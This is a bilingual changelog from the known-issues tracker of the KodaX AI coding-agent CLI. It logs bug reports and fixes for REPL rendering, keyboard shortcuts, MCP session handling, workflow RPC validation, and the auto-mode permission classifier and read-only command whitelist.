### 2026-07-10: Issue 146 added and resolved (v0.7.66)

- 图片路径处理失败时恢复原始文本，并通过非持久化两秒 Toast 提示用户。
- 保留有效图片附件行为；新增回归测试锁定不提交、不写历史的边界。

### 2026-07-10: Issue 145 added and resolved (v0.7.66)
- Resolved the runtime daemon / SDK lifecycle, event replay, permission,
  serialization, protocol-validation, artifact, and host-cleanup gaps found in
  the post-v0.7.63 architecture review.
- Added multi-client socket, restart/replay, listener isolation, active-run
  conflict, protected-path broker, frame-limit, wire-error, subscription-race,
  JSON-safe REPL, ACP storage, diagnostic restore, and LSP close regressions.

### 2026-07-06: Issue 112 resolved (v0.7.62)
- Resolved 112: `ask_user_question` now supports free-text input,
  multi-select with selection bounds, and default-on custom input answers. The
  REPL routes custom choice answers through the existing input dialog, while the
  tool returns normalized `choice` / `choices` and `custom_inputs` fields for
  the model.

### 2026-06-25: Issue 143 resolved (v0.7.57)
- Resolved 143: Auto[llm] speculative classify 窗口默认 500ms + late verdict 被丢弃 → 远程/慢 provider 下 near-100% 误弹确认框 (High).
- Fix (5 workstream, all landed): WS1 late-verdict 采纳（窗口过期改为 `await` 同一 classifyPromise 并采纳裁决 — allow/block 不弹框，仅真 escalate 弹框；比原 peek-race 设计更简洁、无 UI 改动、无闪烁）+ WS2 无 askUser ⇒ 窗口强制 0（修对 SDK/非交互）+ WS3 `autoMode.speculativeWindowMs` config 面 + env 透传（REPL+Space）+ WS4 v0.7.39.md 对账（late-verdict 使 micro-bench 失去正确性意义，按 EVAL_GUIDELINES Layer 1 不补跑付费 bench）+ WS5 防 double-record/settle 验证。
- Verification: coding 3570 passed（1 项 orchestration maxConcurrent 并发计时 flaky，隔离复跑绿，无关）、repl 2135 passed、coding+repl tsc clean；新增 17 个单测（guardrail 7 + permission-config 8 + bootstrap 2）。
- cost-tracker 在 classify.ts:96-98 内部结算恰好一次 → 二次 await 不 double-settle（reviewer code-trace 证实）；迟到 block 现正确喂 denial-tracker（旧路径丢弃曾误记为 breaker error）。

### 2026-06-25: Issue 143 added
- Added 143: Auto[llm] speculative classify 窗口默认 500ms + late verdict 被丢弃 → 远程/慢 provider 下 near-100% 误弹确认框，auto 模式形同虚设 (High, Open).
- Diagnosis (代码实证): 三根因叠加 —— (1) 窗口过期后后台 classify 裁决在 v1 被硬丢弃，即便迟到 allow 也变成必须人点的硬弹窗 (`guardrail.ts:443-449` / `speculative.ts:13-17`); (2) 500ms 是占位值，FEATURE_158 承诺的 Anthropic/DeepSeek/Zhipu micro-bench 从未回填 (文档末尾无报告 + release gate 未勾 + benchmark 无数据); (3) 窗口 500ms 与 classifier timeout 8000ms 的 16× 内部矛盾使远程/慢 provider 误弹成数学必然。REPL 与 Space 均未传 `speculativeWindowMs`，且无 config.json 面。
- Proposed (完整修复，非治标): WS1 采纳 late verdict / peek 模式 (窗口降级为"是否显示 pending UI") + WS2 无 askUser ⇒ 不投机 (修对 SDK/非交互) + WS3 补 `autoMode.speculativeWindowMs` config 面 + WS4 回填 micro-bench 固化默认 + WS5 防 double-record 验证。显式 descope provider/latency-aware knob (采纳 WS1 后冗余)。
- cost-tracker 在 `classify.ts:96-98` 内部结算，每次 classify 恰好一次，与窗口无关 → 采纳 late verdict 不会 double-settle。

### 2026-06-25: Issue 142 added and resolved
- Added and resolved 142: kimi-code thinking-only completion can terminate Worker with only `[Worker]` visible (High).
- Diagnosis: upstream reasoning provider can return a completed thinking-only/whitespace-only turn; KodaX v0.7.56 only retried fully-empty turns, so the Runner could incorrectly accept it as a terminal text-only completion.
- Fix: classify "no user-visible text and no tool calls" as degraded empty output, retry via the existing bounded re-stream path, fail locally if retries are exhausted, and guard the UI against committing bare managed role labels.

### 2026-06-18: Issue 140 resolved (v0.7.52)
- Resolved 140: Published bundle leaves computed `./agent.js` child-executor import, breaking workflow child agents (High).
- Fix: child-executor keeps lazy loading but uses a literal `import('./agent.js')`, and build/release guards reject raw child-executor runtime imports in generated bundles before publishing.
- Verification: fixed release line v0.7.52 was checked at the bundle/package level, not only through source-level TypeScript tests.

### 2026-06-15: Issue 138 added & resolved
- Added & Resolved 138: Workflow host RPC 边界对对象载荷零校验 — `synthesize` 传非数组 inputs 崩裸 TypeError + `runAgent`/`spawnAgent` 缺 name/prompt 静默烧 token (High)
- Root cause: host RPC 边界对标量字符串参数两层校验，但对对象载荷（runAgent/spawnAgent/synthesize/log input）只检查"是对象"后 `as unknown as` 裸转，字段形状零校验；`buildSynthesisPrompt` 同步 `.inputs.map` 让非数组直接崩，runAgent/spawnAgent 的缺字段则静默派发空 objective 子 Agent。
- Fix: runtime 容忍 inputs 为 array/string/object（`normalizeSynthesisInputs/Rubric`）+ script-runner 新增 `readSpawnAgentInput`/`readSynthesizeInput`/`readLogEvent` 替换 4 处裸转、强制 name/prompt 非空 + readOnly 布尔 + rubric 非空 + generator prompt 提示。
- Verification: workflow 全套件 135 passed、agent+coding typecheck clean、`npm run build:packages` success。

### 2026-06-05: Issue 137 added & resolved
- Added & Resolved 137: Streamable HTTP MCP transport drops `Mcp-Session-Id` on sessionful servers (High)
- Root cause: `createStreamableHttpTransport` did not persist the session id returned by initialize and did not attach it to later POST / GET / DELETE requests.
- Fix: persist `Mcp-Session-Id`, inject it into later requests, delay notification stream startup until after the first successful POST, and clear session state on 404 expiry.
- Verification: transport regression tests, MCP provider/tool tests, agent package typecheck, and live `toolMcpCall` smoke against `http://82.156.201.14:4747/api/mcp`.

### 2026-05-16: Issue 132 resolved (v0.7.41)
- Resolved 132: `h2-boundary-runner.test.ts` "session.jsonl" ENOENT — eager-read + retry budget enlargement
- Strategy: structurally eliminate the race window (read content immediately after `findEvalSessionJsonl`'s `fs.stat` succeeds, before git diff / worktree cleanup / 3x fs.writeFile add 200-400ms) instead of just absorbing it
- AgentTaskResult adds `sessionJsonlContent: string | null` (alongside existing `sessionJsonlPath`); persistCell now consumes content directly (no readFile)
- retry budget: 6 attempts × `[50, 100, 200, 400, 800]` ms backoff = ~1.55s total (outlasts Windows AV scan windows observed >150ms in initial fix attempt)
- Verification: 5 sequential full-suite runs (heavy parallel load) green; no warning fired

### 2026-05-16: Issue 132 + Issue 133 added (test flake tracking)
- Added 132: `h2-boundary-runner.test.ts` "session.jsonl" ENOENT race — runner silent error swallow + cleanup race causes intermittent flake under heavy parallel load (Low, Open，调研中，per user 暂不动 runner 代码)
- Added 133: `repo-intelligence/runtime.test.ts` "falls back to OSS when premium returns malformed preturn payloads" intermittent flake under heavy parallel load (Low, Open，独立调研，per user 不推迟到后续版本 milestone)
- 同期 `compaction.test.ts` "keeps partial summary progress when a later summary attempt fails" 加 `{ timeout: 15_000 }` 直接 fix（precedent commit `d4a47bc9` 模式）

### 2026-05-09: Issue 129 added & resolved
- Added 129: Auto 模式下纯只读管道命令被误判为"修改文件"并强制确认 (Medium)
- Resolved 129 in v0.7.38: 三个相互叠加的根因（`2>NUL` 假阳性 + 缺 `findstr` 白名单 + 管道一票否决）以最小切口"strip-then-classify"统一修掉
- 新增 `NULL_DEVICE_REDIRECT_PATTERN` 模块常量被 `isBashReadCommand` / `isBashWriteCommand` 共用；`BASH_SAFE_READ_COMMANDS` 加 `findstr`、`fc`、`where` 三件套
- 新加 8 个 unit test，全包重跑 232/232 PASS

### 2026-04-11: Issue 107 added
- Added 107: harnessProfile 类型命名残留 - H0/H1/H2 应替换为 worker-chain composition (Medium Priority)
- 由 FEATURE_061 Phase 5 识别，237 处引用跨 10 文件，需 v0.7.16 提交后独立处理

### 2026-04-03: Issue 105 added
- Added 105: kodax -c 历史记录未注入 LLM 上下文 - resume 路径可能存在 gitRoot 过滤不一致 (Medium Priority)
- 代码链分析完成，确认代码路径完整但存在多个潜在故障点
- 主要关注: agent.ts 中 storage.list() 未传 gitRoot 参数、旧会话缺少 gitRoot 字段、compact 策略下 initialMessages 不传递

### 2026-03-28: Issues 102-104 resolved
- Resolved 102: Repo-intelligence now reuses the same source-aware file collector across overview and query/index layers
- Resolved 103: managed-task planning now reuses `repoRoutingSignals` across `runKodaX()` and `task-engine`
- Resolved 104: repo-intelligence cache readers now validate runtime JSON shape and treat mismatches as cache invalidation

### 2026-03-28: Issues 102-104 added
- Added 102: Repo-intelligence mixes git-tracked and filesystem-discovered file sets (Medium Priority)
- Added 103: Managed-task planning recomputes repo routing signals in the same workspace (Low Priority)
- Added 104: Repo-intelligence cache JSON is read without runtime shape validation (Low Priority)

### 2026-03-27: Issue 101 resolved
- Resolved 101: Adaptive multi-agent code review loses Generator output and gives Evaluator a truncated handoff (High Priority)
- dependency handoff 现在保留 `Summary + Result artifact + fuller output`，Evaluator 不再只拿到截断摘要
- managed-task transcript 现在会保留非终态 worker 输出，Generator 文本不会在 Evaluator 收口后直接消失
- AMA 新增显式 refinement loop，review 最终答复也改成 final review，而不是 review-of-review

### 2026-03-27: Issue 101 added
- Added 101: Adaptive multi-agent code review loses Generator output and gives Evaluator a truncated handoff (High Priority)
- Generator review text vanishes from UI when Evaluator takes over, and lossy handoff (truncateText 400 chars) limits Evaluator evidence

### 2026-03-23: Issues 013-077 batch resolved
- Resolved 8 legacy low-priority issues (013, 014, 015, 017, 018, 055, 061, 077) at v0.6.17

### 2026-03-23: Issue 100 resolved
- Resolved 100: ACP Server 缺少日志/可观测性输出 (High Priority)
- 新增 `src/acp_logger.ts`，统一将 ACP 日志安全写入 `stderr`，避免污染 ACP `stdout` JSONL 协议流
- 补充 ACP 启动摘要、会话生命周期、prompt 开始/结束、权限协商、取消和错误日志
- 支持 `KODAX_ACP_LOG=off|error|info|debug` 控制 ACP 日志级别，并同步更新 CLI 帮助和 README 文档

### 2026-03-23: Issue 100 added
- Added 100: ACP Server 缺少日志/可观测性输出 (High Priority)
- 问题确认：`kodax acp serve` 当前缺少启动摘要、会话生命周期、权限协商、错误与关闭日志，stdout 又被 ACP JSONL 协议占用，导致实际只能依赖 stderr 做安全日志输出
- 后续修复方向：补充 stderr logger、启动摘要、关键生命周期日志，以及可控日志级别开关

### 2026-03-22: Technical debt audit merged into canonical issue tracker
- Verified and landed the fix batch for `C10`, `H17`, `H18`, `H53`, `H59`, `M37`, `M57`, and `M69` during the cleanup pass
- Rolled the remaining verified technical debt into active issues `094` through `099`, so each unresolved item now has a stable issue home
- Removed the temporary `docs/TECHNICAL_DEBT.md` document after migrating the remaining backlog into `KNOWN_ISSUES.md`

### 2026-03-19: Issue 090 resolved
- Resolved 090: CLI Provider 桥接语义降级：上下文与 MCP 能力丢失 (High Priority)
- 新增 provider capability profile，显式区分 Native API 与 CLI bridge，并记录上下文语义和 MCP 支持边界
- `/model` 与 `/status` 现在会直接披露 bridge provider 的限制：只转发最新一条用户消息，且 MCP 不可用
- 新增 `packages/llm/src/providers/capability-profile.test.ts` 与 `packages/repl/src/interactive/provider-capabilities.test.ts`，防止桥接 provider 再次被误标为原生语义

### 2026-03-19: Issue 089 resolved
- Resolved 089: Feature / Design / Summary 元数据漂移 (High Priority)
- 新增 `tests/tracker-consistency.test.ts`，自动校验 FEATURE_LIST 版本/summary、KNOWN_ISSUES summary/最高优先级 open issue，以及关键 design 文件存在性
- 同步修正 KNOWN_ISSUES summary 漂移，后续再发生同类问题会直接由测试报错

### 2026-03-18: Strategic comparison backlog intake
- Added 089: Feature / Design / Summary 元数据漂移 (High Priority)
- Added 090: CLI Provider 桥接语义降级：上下文与 MCP 能力丢失 (High Priority)
- Added 091: 缺少一等公民 MCP / Web Search / Code Search 工具体系 (High Priority)
- Added 092: Team 模式已暴露但原生多 Agent 架构仍未闭环 (High Priority)
- Added 093: 缺少 IDE / Desktop / Web 一体化分发表面 (Medium Priority)
- 来源：对标 opencode / Gemini CLI / Codex CLI / Claude Code 的差距分析，并已同步映射到 feature backlog

### 2026-03-16: Issue 088 新增并修复
- Added & Resolved 088: 消息列表视口布局不稳定 - 底部区域跳动/最后一行被裁剪 (High Priority)
- 核心变更：引入 Viewport Budget + Transcript Layout 架构
  1. 新增 `viewport-budget.ts` 统一计算底部区块行数
  2. 新增 `transcript-layout.ts` 将消息渲染改为扁平 TranscriptRow[] 数据模型
  3. StatusBar 导出 `getStatusBarText()` 纯函数供预算计算复用
  4. MessageList 移除 Static/Dynamic 分割，改为统一 TranscriptRow 渲染
  5. AutocompleteSuggestions 状态管理提升到父组件
  6. Select 对话框选项根据 viewport budget 截断
- Code Review 遗留 5 个未修复问题（model fallback、paddingY 未扣除等）
- 新增 7 个测试用例（viewport-budget 3 + transcript-layout 4）
- 版本：v0.5.39

### 2026-03-13: Issue 087 修复
- Added & Resolved 087: 自动补全触发冲突 - @文件路径中/错误触发命令补全 (Medium Priority)
- 问题：输入 `@.kodax/` 时，路径中的 `/` 错误触发命令补全
- 根因：多个 Completer 的 `canComplete()` 只检查触发符位置，未检查是否在有效触发位置（开头或空格后）
- 解决方案：统一规则 - `/` 和 `@` 不在开头时，前面必须有空格才能触发补全
- 修改文件：
  - `packages/repl/src/interactive/autocomplete.ts` - FileCompleter, CommandCompleter
  - `packages/repl/src/interactive/autocomplete-provider.ts` - shouldTrigger
  - `packages/repl/src/interactive/completers/argument-completer.ts` - ArgumentCompleter
  - `packages/repl/src/interactive/completers/skill-completer.ts` - SkillCompleter

### 2026-03-13: Issue 087 修复
- Added & Resolved 087: 自动补全触发冲突 - @文件路径中/错误触发命令补全 (Medium Priority)
- 问题：输入 `@.kodax/` 时，路径中的 `/` 错误地触发了命令补全
- 根因：各 Completer 的 `canComplete()` 只检查最后一个 `/` 或 `@`，没有验证是否在有效的触发位置
- 修复：统一触发规则 - `/` 和 `@` 在输入中段时，前面必须有空格才能触发
- 修改文件：
  - `packages/repl/src/interactive/autocomplete.ts`
  - `packages/repl/src/interactive/autocomplete-provider.ts`
  - `packages/repl/src/interactive/completers/argument-completer.ts`
  - `packages/repl/src/interactive/completers/skill-completer.ts`
- 测试：71 个测试全部通过，- 版本：v0.5.33

### 2026-03-12: Issue 086 新增
- Added 086: 自动补全前缀匹配方向错误导致超长输入仍匹配短选项 (High Priority)
- 根因分析：`combinedMatch()` 中的 `prefixMatch()` 检查方向错误，检查的是"选项是否以用户输入开头"而非"用户输入是否以选项开头"
- 现象：输入 `/model zhipu-coding` 时，补全列表仍显示 `zhipu` 选项，按回车会替换为 `/model zhipu`
- 影响文件：`packages/repl/src/interactive/fuzzy.ts`, `autocomplete-provider.ts`, `autocomplete.ts`, `argument-completer.ts`

### 2026-03-12: Issue 083 修复
- Resolved 083: 缺少快捷键系统 (Medium Priority)
- 实现内容：
  1. 创建集中式快捷键注册表 (ShortcutsRegistry)
  2. 创建 useShortcut React Hook 集成 KeypressContext
  3. 定义默认快捷键（中断、清屏、帮助、思考等）
  4. 添加 GlobalShortcuts 组件注册全局快捷键
  5. 集成 ShortcutsProvider 到 InkREPL
  6. 帮助面板仅在输入为空时显示，发送后自动隐藏
- GPT Review 后修复：
  1. `?` 快捷键优先级从 -10 提升到 150（高于 InputPrompt 的 100）
  2. 添加 Shift+Tab 转义序列 `\x1b[Z` 支持
  3. 移除 toggleWorkMode 快捷键（语义错误）
  4. 移除用户配置相关代码（按用户要求不实现）
- 修改文件：`packages/repl/src/ui/shortcuts/` 目录下 7 个文件 + `InkREPL.tsx` + `InputPrompt.tsx` + `keypress-parser.ts`
- 设计决策：按用户要求不实现用户配置文件，保持简洁

### 2026-03-12: Issue 085 修复
- Added & Resolved 085: 只读 Bash 命令白名单未在非 plan 模式复用 (Medium Priority)
- 修复内容：
  1. 将 `isBashReadCommand()` 检查移到所有模式下都生效
  2. 将只读命令检查移到**受保护路径检查之前**，项目目录外的只读命令也能自动放行
- 修改文件：`packages/repl/src/ui/InkREPL.tsx`, `packages/repl/src/interactive/repl.ts`

### 2026-03-12: Issue 084 新增
- Added 084: 流式响应长时间静默中断无任何提示 (High Priority)
- 现象：长时间（9小时）后会话静默中断，无重试/错误信息，API 无调用日志
- 可能原因：流式响应 `for await` 循环在网络断开时静默结束，或超时机制未生效

### 2026-03-11: Won't Fix Issues 归档
- Archived 3 Won't Fix issues to ISSUES_ARCHIVED.md:
  - 039: 死代码 printStartupBanner (误报)
  - 053: /help 命令输出重复渲染
  - 063: Shift+Enter 换行功能失效
- Remaining: 10 Open issues only

### 2026-03-11: Issue 058 归档
- Issue 058 (终端流式输出闪烁问题) 归档到 ISSUES_ARCHIVED.md
- VS Code Terminal 兼容性问题已确认解决方案（关闭 GPU 加速）
- Remaining: 10 Open, 3 Won't Fix

### 2026-03-11: Issue 归档
- 31 resolved issues archived to ISSUES_ARCHIVED.md
- Remaining: 10 Open, 1 Partially Resolved, 3 Won't Fix
- Issue 083 added: 缺少快捷键系统 (Medium Priority)

### 2026-03-11: Issue 状态审查更新
- **Issue 006**: Open → Resolved (存储层 `getFeatureByIndex()` 添加了范围验证)
- **Issue 039**: Open → Won't Fix (误报 - `printStartupBanner` 函数实际在 `repl.ts` 第 156 行被调用，非死代码)
- **Issue 060**: Deferred → Resolved (定时器已同步：StreamingContext flush 80ms 与 Spinner 动画帧 80ms 同步)
- **Issue 067**: Open → Resolved (v0.5.27 实现了正确的重试循环和回调式 UI 通知)
- **Issue 069**: Open → Resolved (`toolAskUserQuestion` 工具已存在于 `packages/coding/src/tools/ask-user-question.ts`)
- **Issue 070**: Open → Resolved (代码审查确认换行符在流式管道中被正确保留，非 KodaX 代码问题)
- **Issue 081**: Open → Resolved (Provider 已使用 `useMemo` 记忆化，所有回调使用 `useCallback` 包装)
- 更新 Summary 统计: 10 Open, 32 Resolved, 1 Partially Resolved, 3 Won't Fix

### 2026-02-28: Issue 052 修复
- Resolved 052: 受保护路径确认对话框显示错误选项
- 修复 `gitRoot` 变量读取错误：从 `options.context?.gitRoot` 改为 `context.gitRoot`
- 新增 `isCommandOnProtectedPath()` 函数检测 bash 命令中的受保护路径
- 扩展受保护路径检查：同时覆盖 `write`/`edit` 工具和 `bash` 命令
- 修改文件：`InkREPL.tsx`, `permission/permission.ts`, `permission/index.ts`

### 2026-02-28: Issue 051 修复
- Resolved 051: 权限确认取消时无提示
- 在 `beforeToolExecute` 中用户拒绝确认时添加取消提示消息
- 修改文件：`packages/repl/src/ui/InkREPL.tsx`

### 2026-02-27: Issue 002 标记为 Won't Fix
- Issue 002 (/plan 命令未使用 _currentConfig 参数) 标记为 Won't Fix
- 理由：下划线前缀是 TypeScript 标准约定，表示"故意不使用"
- 类型签名要求该参数，无法删除
- 无实际功能问题

### 2026-02-27: Issue 001 已修复
- Issue 001 (未使用常量 PLAN_GENERATION_PROMPT) 已修复
- 删除了 `packages/repl/src/common/plan-mode.ts` 中未使用的 `PLAN_GENERATION_PROMPT` 常量（25 行代码）
- 该常量从未被 `generatePlan` 函数使用，是纯粹的死代码删除

### 2026-02-27: Issue 046 最终修复
- Issue 046 (Session 恢复时消息显示异常) 已完全修复
- 根本原因分析和修复：
  1. **用户消息重复**：`InkREPL.tsx` 和 `agent.ts` 都添加用户消息，删除前者的 push 操作
  2. **消息截断**：`MessageList.tsx` 默认 `maxLines=20` 太小，改为 1000
  3. **[Complex content]**：纯 tool_result 消息返回空字符串并在 UI 层过滤
  4. **thinking 内容显示**：`extractTextContent` 不应提取 thinking 块内容
- 修改文件：`InkREPL.tsx`, `MessageList.tsx`, `message-utils.ts`

### 2026-02-26: Issue 046 重新打开
- Issue 046 (Session 恢复时消息显示异常) 并未完全修复
- 发现更多问题：
  1. 用户消息重复显示（同一消息出现两遍）
  2. Assistant 回复被截断（显示 `... (33 more lines)`）
  3. tool_result 仍显示为 [Complex content]
- 提升优先级为 High

### 2026-02-26: Issue 046 部分修复（后发现问题未解决）
- 扩展 extractTextContent 支持 thinking/tool_use/redacted_thinking 块
- 但后续测试发现仍有用户消息重复、回复截断等问题

### 2026-02-26: Issue 036 修复
- Resolved 036: React 状态同步潜在问题 - 将三个独立 useState 合并为单一状态对象，确保原子更新

### 2026-02-26: Issue 037 状态更新
- Resolved 037: 两套键盘事件系统冲突 - InputPrompt 已迁移使用 KeypressContext
- InkREPL 现使用 KeypressProvider 包裹，使用优先级系统注册处理器
- 当前 Open Issues 降至 12 个

### 2026-02-26: Issue 047 新增
- Added 047: 流式输出时界面闪烁 (Medium Priority)
- 高速流式输出时界面出现闪烁，可能与 Ink 渲染频率有关

### 2026-02-26: Issue 019 修复
- Resolved 019: 状态栏 Session ID 显示问题 - 移除截断逻辑，显示完整 Session ID
- 修正 KNOWN_ISSUES.md 中过时的描述（原描述针对已废弃的 status-bar.ts）
- 当前 Open Issues 降至 12 个

### 2026-02-26: Issue 011 & 012 修复
- Resolved 011: 命令预览长度不一致 - 统一使用 PREVIEW_MAX_LENGTH 常量
- Resolved 012: ANSI Strip 性能问题 - 缓存正则表达式避免重复编译
- 更新 Issue 011 状态（之前已修复但未更新状态）
- 当前 Open Issues 降至 15 个

### 2026-02-25: Issue 045 新增
- Added 045: Spinner 出现时问答顺序颠倒 (High Priority)
- 问题表现与 Issue 040 类似，都涉及渲染顺序问题
- 需要进一步排查 Spinner 组件与 MessageList 的渲染顺序关系

### 2026-02-25: Issue 040 修复完成
- Resolved 040: REPL 显示问题 - 命令输出渲染位置错误
- 最终方案：捕获 console.log 输出并添加到 history
- 命令输出现在按正确顺序出现在用户消息之后
- 相关提交：fddc97c, 9c40f40

### 2026-02-24: Issue 040 重新打开
- Issue 040 之前的修复只解决了部分问题
- 新发现的根本问题：命令输出（/help, /model 等）渲染在 Banner 下面、用户消息上面
- 根因：console.log 被 Ink patchConsole 捕获后渲染在 MessageList 之前的位置
- 解决方案：修改命令返回输出字符串，添加到 history 而非使用 console.log

### 2026-02-24: Issue 040 修复 (v0.4.2)
- Resolved 040: REPL 显示问题 - Banner重复/消息双重输出
- 修复内容：
  1. Banner 使用 Ink `<Static>` 组件固定在顶部
  2. 移除冗余的 `console.log` 用户消息输出
  3. MessageList 在流式响应时过滤掉最后一条 assistant 历史
  4. 添加 React 状态更新等待确保渲染顺序正确

### 2026-02-24: v0.4.0 发布 + Issue 040 更新
- 完成架构重构：@kodax/core + @kodax/repl monorepo
- 更新 Issue 040：添加实际测试观察结果
  - Banner 延迟显示（首次交互后才出现）
  - 用户消息双重显示（console.log + MessageList）
  - [Complex content] 与实际内容重复显示
  - 命令输出实际可见（问题 3 部分缓解）
  - 新发现 punycode 弃用警告（低优先级）
- 修复计划调整为短期快速修复 + 长期架构重构

### 2026-02-24: Issue 044 修复
- Resolved 044: 流式输出时 Ctrl+C 延迟生效
- 根因：AbortSignal 未传递给底层 SDK，HTTP 请求无法被取消
- 修复：传递 signal 给 Anthropic/OpenAI SDK 的 create 方法
- 参考 Gemini CLI 的 abort 处理模式实现
- 更新 6 个文件实现完整的中断功能

### 2026-02-23: Issue 040 详细分析
- 深度分析 040: REPL 显示严重问题
- 发现问题远超预期：重复消息、占位符、命令不可见、顺序混乱
- 对比 Gemini CLI 的 ConsolePatcher 架构
- 提出短期修复和长期重构方案
- 长期方案融合到 v0.4.0 monorepo 重构计划

### 2026-02-23: Issue 044 新增
- Added 044: 流式输出时 Ctrl+C 延迟生效 (High Priority)
- 根因：流式迭代期间 Ctrl+C 事件被延迟处理
- 043 修复了 AbortSignal 传递，但 Ctrl+C 按键事件处理仍有问题

### 2026-02-23: Issue 043 修复
- Resolved 043: 流式响应中断不完全
- 添加 AbortSignal 传递链：UI → runKodaX → provider → SDK
- 参考 Gemini CLI 的 abort 处理模式实现
- 更新 7 个文件实现完整的中断功能

### 2026-02-23: Issue 035 后续修复
- Resolved 041: 历史导航清空输入无法恢复
- Resolved 042: Shift+Enter/Ctrl+J 换行无效
- Added 043: 流式响应中断不完全（需要传递 AbortSignal 到 API 调用）

### 2026-02-23: REPL 显示问题
- Added 040: REPL 历史显示乱序 - Banner 出现在对话中间 (High Priority)
- 根因：console.log 与 MessageList 双重输出 + Ink patchConsole 机制导致渲染顺序混乱
- 解决方案：移除冗余的 console.log 用户输入输出

### 2026-02-22: Issue 状态更新
- Issue 037 (两套键盘事件系统冲突) → 计划在 v0.4.0 解决，已融合到 feature design
- Issue 038 (输入焦点竞态条件) → Won't Fix，理论问题无实际影响
- Issue 039 (死代码 printStartupBanner) → 计划在 v0.4.0 解决，已融合到 feature design
- 更新 v0.4.0 feature design 文档，添加同步解决的已知问题章节

### 2026-02-22: REPL 代码审查
- Added 035: Backspace 检测边缘情况 (High Priority)
- Added 036: React 状态同步潜在问题 (Medium Priority)
- Added 037: 两套键盘事件系统冲突 (Medium Priority)
- Added 038: 输入焦点竞态条件 (Low Priority)
- Added 039: 死代码 printStartupBanner (Low Priority)
- 所有新 issue 都包含详细的根因分析和安全修复方案
- Issue 037, 038, 039 推迟到 v0.4.0 处理

### 2026-02-22: 代码质量修复
- Resolved 008: 交互提示缺少输入验证
- Resolved 009: 不安全的类型断言

### 2026-02-21: 格式更新 (v0.3.3)
- 更新 KNOWN_ISSUES.md 格式以符合新版 known-issues-tracker 技能规范
- 添加 `Introduced` 和 `Fixed` 版本追踪字段
- 根据提交历史推断问题引入版本（v0.3.1: 交互式 UI 首次引入）

### 2026-02-20: v0.3.3 流式显示修复
- Resolved 031: Thinking 内容不显示
- Resolved 032: 非流式输出
- Resolved 033: Banner 消失
- Resolved 034: /help 输出不可见
- Added 28 test cases

### 2026-02-20: Phase 6-8 完成与会话管理修复
- Resolved 029: --continue 会话不恢复
- Resolved 030: gitRoot 未设置

### 2026-02-20: v0.3.2 高优先级问题修复
- Resolved 026: Resize handler 空引用
- Resolved 027: 异步上下文直接退出
- Resolved 028: 超宽终端分隔符

### 2026-02-20: 按键问题修复
- Resolved 023: Delete 键无效
- Resolved 024: Backspace 键无效
- Resolved 025: Shift+Enter 换行无效

### 2026-02-19: 代码审查与重构
- Resolved 020: 资源泄漏 - Readline 接口
- Resolved 021: 全局可变状态
- Resolved 022: 函数过长
- Added open issues 001-018 from code review
